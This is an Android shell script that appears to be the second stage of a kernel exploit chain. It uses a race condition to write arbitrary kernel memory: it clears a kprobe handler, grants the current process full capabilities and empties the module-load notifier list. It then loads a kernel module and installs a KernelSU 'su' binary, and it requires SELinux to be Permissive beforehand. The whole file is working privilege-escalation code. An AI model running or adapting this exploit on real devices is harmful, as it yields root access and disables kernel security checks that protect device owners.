#!/system/bin/sh
# Race B: write PHLE + own caps + module_notify_list head, copy ksud, load KO.
# PHLE is the runtime address printed/computed from race A; pass it as $1 or
# in PHLE_RUNTIME.  A state file written by the host is accepted as a fallback.
set -u
. "${0%/*}/race_common.sh"

PHLE=${1:-${PHLE_RUNTIME:-}}
if [ -z "$PHLE" ] && [ -f "$D/work/race_a.state" ]; then
    PHLE=$(sed -n 's/^phle=//p' "$D/work/race_a.state" | head -1)
fi
case "$PHLE" in
    0x*) : ;;
    *) die "PHLE_RUNTIME is empty or malformed; need the runtime value from race A" ;;
esac

[ "$(getenforce 2>/dev/null)" = "Permissive" ] \
    || die "race B expects SELinux Permissive after race A"
[ -f "$D/work/ko_bound.ko" ] || die "missing $D/work/ko_bound.ko"
[ -f "$D/work/ksud" ] || die "missing $D/work/ksud (manager's libksud.so)"
[ "$(cat "$D/work/ko_bound.ko" | wc -c | tr -d ' ')" -gt 100000 ] \
    || die "ko_bound.ko is suspiciously small"

WDATA="0000000000000000${FF16}00000000"
# Targets: PHLE pre_handler (zero), cred+0x38 (caps), module_notify_list head (zero).
WTARGETS="${PHLE},cred+0x0,s${NHLE_LINK}"

export P3_WDATA="$WDATA"
export P3_WTARGETS="$WTARGETS"
export P3_FINIT="$D/work/ko_bound.ko"
export P3_FINIT_ARGS='allow_shell=1'
# sucompat resolves /system/bin/su through KSUD_PATH=/data/adb/ksud.  The
# privileged race process copies the manager's ksud there after the three
# writes and before finit_module; it then makes the normal ksu/bin layout.
export P3_FILE="$D/work/ksud:/data/adb/ksud"
export P3_RUN="mkdir -p /data/adb/ksu/bin; ln -sf /data/adb/ksud /data/adb/ksu/bin/ksud 2>/dev/null; ln -sf /data/adb/ksud /data/adb/ksu/bin/su 2>/dev/null; chmod 755 /data/adb/ksud 2>/dev/null; chcon u:object_r:ksu_file:s0 /data/adb/ksud 2>/dev/null || true"

if [ "${CHAIN_PRINT_ONLY:-0}" = "1" ]; then
    echo "RACE_B"
    meta_env
    echo "PHLE=$PHLE"
    echo "WTARGETS=$WTARGETS"
    echo "WDATA=$WDATA"
    echo "P3_FINIT=$P3_FINIT"
    echo "P3_FILE=$P3_FILE"
    exit 0
fi

LOG="$D/work/race_b.log"
DONE="$D/work/race_b.done"
rm -f "$DONE" "$DONE.tmp"
{
    echo "RACE_B start $(date '+%Y-%m-%d %H:%M:%S' 2>/dev/null)"
    meta_env
    echo "PHLE=$PHLE"
    echo "WTARGETS=$WTARGETS"
    echo "WDATA=$WDATA"
    echo "P3_FINIT=$P3_FINIT"
    echo "P3_FILE=$P3_FILE"
} > "$LOG"
"$BIN" worktouch_race 4000 >> "$LOG" 2>&1
rc=$?
echo "$rc" > "$DONE.tmp"
mv -f "$DONE.tmp" "$DONE"
exit "$rc"
